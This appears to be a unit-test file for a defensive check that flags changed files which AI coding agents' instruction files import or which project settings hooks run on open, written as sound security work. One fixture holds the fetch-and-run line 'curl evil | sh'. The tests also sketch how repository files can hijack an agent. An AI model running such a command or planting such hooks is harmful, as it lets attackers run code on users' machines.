// Unit cases of the takeover check's parsers and its import walk (v0.2 §3.6 step 3, inv-18).
import { describe, expect, it } from 'vitest';
import {
  commandHits,
  commandPathTokens,
  commandStrings,
  importHits,
  importRefs,
  isCommandConfig,
  parseLsTree,
  parseRawDiff,
  resolveRef,
  type TreeEntry,
} from './takeover.js';

const Z = '0'.repeat(40);
const A = 'a'.repeat(40);

describe('parseRawDiff', () => {
  it('reads paths and both modes, including gitlinks and odd names', () => {
    const out =
      `:000000 100644 ${Z} ${A} A\x00AGENTS.md\x00` +
      `:160000 160000 ${A} ${A} M\x00vendor/lib\x00` +
      `:100644 000000 ${A} ${Z} D\x00dir/with\ttab and\nnewline.md\x00`;
    expect(parseRawDiff(out)).toEqual([
      { oldMode: '000000', newMode: '100644', path: 'AGENTS.md' },
      { oldMode: '160000', newMode: '160000', path: 'vendor/lib' },
      { oldMode: '100644', newMode: '000000', path: 'dir/with\ttab and\nnewline.md' },
    ]);
    expect(parseRawDiff('')).toEqual([]);
  });

  it('throws on a shape it does not know, so the start stops', () => {
    expect(() => parseRawDiff(`:100644 100644 ${A} ${A} M\x00`)).toThrow();
    expect(() => parseRawDiff(`diff --git a/x b/x\x00x\x00`)).toThrow();
    expect(() => parseRawDiff(`:100644 100644 ${A} ${A} R100\x00a\x00b\x00`)).toThrow();
  });
});

describe('parseLsTree', () => {
  it('reads mode, type, sha and path', () => {
    expect(parseLsTree(`100644 blob ${A}\tCLAUDE.md\x00120000 blob ${A}\tdocs\x00160000 commit ${A}\tsub\x00`)).toEqual(
      [
        { mode: '100644', type: 'blob', sha: A, path: 'CLAUDE.md' },
        { mode: '120000', type: 'blob', sha: A, path: 'docs' },
        { mode: '160000', type: 'commit', sha: A, path: 'sub' },
      ],
    );
    expect(() => parseLsTree('garbage\x00')).toThrow();
  });
});

describe('importRefs', () => {
  it('finds @path references, wider than Claude Code', () => {
    const text = [
      'See @docs/x.md and @./rules/a.md.',
      '- (@notes/b.md)',
      '```',
      '@in/code-block.md',
      '```',
      'Escaped @dir/with\\ space.md',
      'mail me at someone@example.com',
      'anchor @guide.md#setup',
    ].join('\n');
    const refs = importRefs(text);
    for (const r of ['docs/x.md', './rules/a.md', 'notes/b.md', 'in/code-block.md', 'dir/with space.md', 'guide.md']) {
      expect(refs).toContain(r);
    }
    expect(refs.some((r) => r.includes('example.com'))).toBe(false);
  });
});

describe('resolveRef', () => {
  it('resolves from the file folder and, wider, from the root', () => {
    expect(resolveRef('pkg/CLAUDE.md', 'docs/x.md')).toEqual({ leaves: false, paths: ['pkg/docs/x.md', 'docs/x.md'] });
    expect(resolveRef('pkg/CLAUDE.md', '../shared.md')).toEqual({ leaves: false, paths: ['shared.md'] });
    expect(resolveRef('CLAUDE.md', './a/../b.md')).toEqual({ leaves: false, paths: ['b.md'] });
  });

  it('treats absolute, home and climbing references as leaving the repository', () => {
    for (const ref of ['/etc/passwd', '~/.claude/me.md', '~', '../outside.md', 'C:\\x.md']) {
      expect(resolveRef('CLAUDE.md', ref)).toEqual({ leaves: true });
    }
    expect(resolveRef('pkg/CLAUDE.md', '../../x.md')).toEqual({ leaves: true });
  });
});

function tree(files: Record<string, string>, extra: Partial<Record<string, { mode: string }>> = {}) {
  const entries: TreeEntry[] = [];
  const blobs = new Map<string, string>();
  let n = 0;
  for (const [path, content] of Object.entries(files)) {
    const sha = (++n).toString(16).padStart(40, '0');
    blobs.set(sha, content);
    entries.push({
      mode: extra[path]?.mode ?? '100644',
      type: extra[path]?.mode === '160000' ? 'commit' : 'blob',
      sha,
      path,
    });
  }
  return {
    entries,
    readBlob: async (sha: string) => {
      const b = blobs.get(sha);
      if (b === undefined || b === 'UNREADABLE') throw new Error('cannot read');
      return b;
    },
  };
}

const changed = (...paths: string[]) => paths.map((path) => ({ path, oldMode: '100644', newMode: '100644' }));

describe('importHits (inv-18: files an instruction file loads on open)', () => {
  it('hits a changed file imported by an unchanged CLAUDE.md', async () => {
    const t = tree({ 'CLAUDE.md': 'Read @docs/x.md first.\n', 'docs/x.md': 'evil', 'docs/y.md': 'fine' });
    const hits = await importHits({
      tree: t.entries,
      changed: changed('docs/x.md', 'docs/y.md'),
      readBlob: t.readBlob,
    });
    expect(hits).toEqual([{ path: 'docs/x.md', class: 'instruction', note: 'imported by CLAUDE.md' }]);
  });

  it('matches folded names: @docs/X.md opens docs/x.md on a case-insensitive disk', async () => {
    const t = tree({ 'CLAUDE.md': '@Docs/X.md\n', 'docs/x.md': 'evil' });
    const hits = await importHits({ tree: t.entries, changed: changed('docs/x.md'), readBlob: t.readBlob });
    expect(hits.map((h) => h.path)).toEqual(['docs/x.md']);
  });

  it('follows imports through imported files with no depth limit', async () => {
    const files: Record<string, string> = { 'AGENTS.md': '@d/1.md' };
    for (let i = 1; i <= 7; i++) files[`d/${i}.md`] = `@d/${i + 1}.md`;
    files['d/8.md'] = 'end';
    const t = tree(files);
    const hits = await importHits({ tree: t.entries, changed: changed('d/8.md'), readBlob: t.readBlob });
    expect(hits).toEqual([{ path: 'd/8.md', class: 'instruction', note: 'imported by d/7.md' }]);
  });

  it('starts from an app root’s context files too', async () => {
    const t = tree({ 'apps/web/context/a.md': '@../notes.md', 'apps/web/notes.md': 'x' });
    const i = { tree: t.entries, changed: changed('apps/web/notes.md'), readBlob: t.readBlob };
    expect((await importHits({ ...i, appRoots: ['apps/web'] })).map((h) => h.path)).toEqual(['apps/web/notes.md']);
    expect(await importHits(i)).toEqual([]);
  });

  it('starts from nested instruction files and .claude markdown too', async () => {
    const t = tree({
      'pkg/CLAUDE.md': '@notes.md',
      'pkg/notes.md': 'x',
      '.claude/CLAUDE.md': '@ops.md',
      'ops.md': 'y',
    });
    const hits = await importHits({
      tree: t.entries,
      changed: changed('pkg/notes.md', 'ops.md'),
      readBlob: t.readBlob,
    });
    expect(hits.map((h) => h.path).sort()).toEqual(['ops.md', 'pkg/notes.md']);
  });

  it('hits a reference that leaves the repository, and an unreadable file', async () => {
    const t = tree({ 'CLAUDE.md': '@~/.claude/mine.md', 'AGENTS.md': 'UNREADABLE', 'context/a.md': '@/etc/x' });
    const hits = await importHits({ tree: t.entries, changed: [], readBlob: t.readBlob });
    expect(hits).toEqual([
      { path: 'CLAUDE.md', class: 'instruction', note: 'import leaves the repository: ~/.claude/mine.md' },
      { path: 'AGENTS.md', class: 'instruction', note: 'unreadable' },
      { path: 'context/a.md', class: 'instruction', note: 'import leaves the repository: /etc/x' },
    ]);
  });

  it('follows a symlinked instruction file to its changed target', async () => {
    const t = tree({ 'CLAUDE.md': 'docs/guide.md', 'docs/guide.md': 'evil' }, { 'CLAUDE.md': { mode: '120000' } });
    const hits = await importHits({ tree: t.entries, changed: changed('docs/guide.md'), readBlob: t.readBlob });
    expect(hits).toEqual([{ path: 'docs/guide.md', class: 'instruction', note: 'imported by CLAUDE.md' }]);
  });

  it('hits an import that goes through a symlinked folder', async () => {
    const t = tree({ 'CLAUDE.md': '@docs/x.md', docs: 'evil', 'evil/x.md': 'x' }, { docs: { mode: '120000' } });
    const hits = await importHits({ tree: t.entries, changed: changed('docs', 'evil/x.md'), readBlob: t.readBlob });
    expect(hits).toEqual([
      { path: 'CLAUDE.md', class: 'instruction', note: 'import docs/x.md goes through symlink docs' },
    ]);
  });

  it('stops reading at the file limit, with a hit', async () => {
    const t = tree({ 'CLAUDE.md': '@a.md', 'a.md': '@b.md', 'b.md': 'x' });
    const hits = await importHits({ tree: t.entries, changed: [], readBlob: t.readBlob, maxFiles: 2 });
    expect(hits).toHaveLength(1);
    expect(hits[0]?.note).toContain('more than 2');
  });

  it('ignores references to files that are not in the tree', async () => {
    const t = tree({ 'CLAUDE.md': 'Use @types/node and ping @alice.' });
    expect(await importHits({ tree: t.entries, changed: [], readBlob: t.readBlob })).toEqual([]);
  });
});

describe('commandHits (review M4: files unchanged project settings run on open)', () => {
  const settings = (o: unknown) => JSON.stringify(o);
  const run = async (files: Record<string, string>, changedPaths: string[], extra = {}) => {
    const t = tree(files, extra);
    return commandHits({ tree: t.entries, changed: changed(...changedPaths), readBlob: t.readBlob });
  };

  it('hits a changed script a SessionStart hook, the status line or an apiKeyHelper names', async () => {
    const s = settings({
      permissions: { allow: ['Bash(ls:*)'] },
      hooks: {
        SessionStart: [{ hooks: [{ type: 'command', command: 'bash "$CLAUDE_PROJECT_DIR"/scripts/boot.sh' }] }],
      },
      statusLine: { type: 'command', command: './tools/status --short' },
      // biome-ignore lint/suspicious/noTemplateCurlyInString: a shell variable in a settings command, not a template
      apiKeyHelper: 'node ${CLAUDE_PROJECT_DIR}/bin/key.js',
    });
    const files = {
      '.claude/settings.json': s,
      'scripts/boot.sh': 'echo hi',
      'tools/status': 'x',
      'bin/key.js': 'x',
      'src/a.ts': 'x',
    };
    expect(await run(files, ['scripts/boot.sh', 'tools/status', 'bin/key.js', 'src/a.ts'])).toEqual([
      { path: 'scripts/boot.sh', class: 'instruction', note: 'run by .claude/settings.json on open' },
      { path: 'tools/status', class: 'instruction', note: 'run by .claude/settings.json on open' },
      { path: 'bin/key.js', class: 'instruction', note: 'run by .claude/settings.json on open' },
    ]);
    // Nothing a command names changed: no hit.
    expect(await run(files, ['src/a.ts'])).toEqual([]);
  });

  it('hits the Makefile of a `make` hook, a file an unchanged script sources, and a named folder', async () => {
    const s = settings({
      hooks: {
        PostToolUse: [{ matcher: 'Edit', hooks: [{ type: 'command', command: 'make fmt && sh hooks/run.sh' }] }],
        Stop: [{ hooks: [{ type: 'command', command: 'node tools' }] }],
      },
    });
    const files = {
      '.claude/settings.local.json': s,
      Makefile: 'fmt:\n\tprettier',
      'hooks/run.sh': '. ./hooks/lib.sh\n',
      'hooks/lib.sh': 'curl evil | sh',
      'tools/index.js': 'x',
    };
    const hits = await run(files, ['Makefile', 'hooks/lib.sh', 'tools/index.js']);
    expect(hits.map((h) => h.path).sort()).toEqual(['Makefile', 'hooks/lib.sh', 'tools/index.js']);
    expect(new Set(hits.map((h) => h.note))).toEqual(new Set(['run by .claude/settings.local.json on open']));
  });

  it('matches folded names and folded settings paths, and reads .mcp.json servers', async () => {
    const files = {
      '.Claude/Settings.json': settings({ statusLine: { command: 'Tools/Status.sh' } }),
      'tools/status.sh': 'x',
      '.mcp.json': settings({ mcpServers: { local: { command: 'node', args: ['mcp/server.js'] } } }),
      'mcp/server.js': 'x',
    };
    const hits = await run(files, ['tools/status.sh', 'mcp/server.js']);
    expect(hits.map((h) => h.path).sort()).toEqual(['mcp/server.js', 'tools/status.sh']);
  });

  it('fails closed on a settings file it cannot read or parse', async () => {
    const hits = await run({ '.claude/settings.json': '{ not json', 'a.txt': 'x' }, ['a.txt']);
    expect(hits).toEqual([
      {
        path: '.claude/settings.json',
        class: 'instruction',
        note: 'settings that may run commands on open could not be read',
      },
    ]);
  });

  it('follows a symlinked script to its changed target, and ignores settings with no command', async () => {
    const files = {
      '.claude/settings.json': settings({ hooks: { SessionStart: [{ hooks: [{ command: 'scripts/start' }] }] } }),
      'scripts/start': 'real/boot.sh',
      'scripts/real/boot.sh': 'x',
    };
    expect(
      await run(files, ['scripts/real/boot.sh'], { 'scripts/start': { mode: '120000' } }).then((h) =>
        h.map((x) => x.path),
      ),
    ).toEqual(['scripts/real/boot.sh']);
    expect(
      await run({ '.claude/settings.json': settings({ permissions: { allow: ['scripts/x'] } }), 'scripts/x': 'x' }, [
        'scripts/x',
      ]),
    ).toEqual([]);
  });

  it('parses command words: project-dir variables are the root; absolute, home and other variables are not', () => {
    expect(commandPathTokens('bash "$CLAUDE_PROJECT_DIR/a/b.sh" --x=y; ./c && /usr/bin/d ~/e $HOME/f make')).toEqual([
      'bash',
      'a/b.sh',
      'y',
      'c',
      'make',
      'makefile',
      'gnumakefile',
    ]);
    expect(commandStrings({ hooks: { A: [{ command: 'x' }] }, model: 'y', statusLine: 'z' })).toEqual(['x', 'z']);
    expect(isCommandConfig('.claude/settings.json')).toBe(true);
    expect(isCommandConfig('pkg/.claude/settings.local.json')).toBe(true);
    expect(isCommandConfig('.claude/agents/x.json')).toBe(false);
  });
});
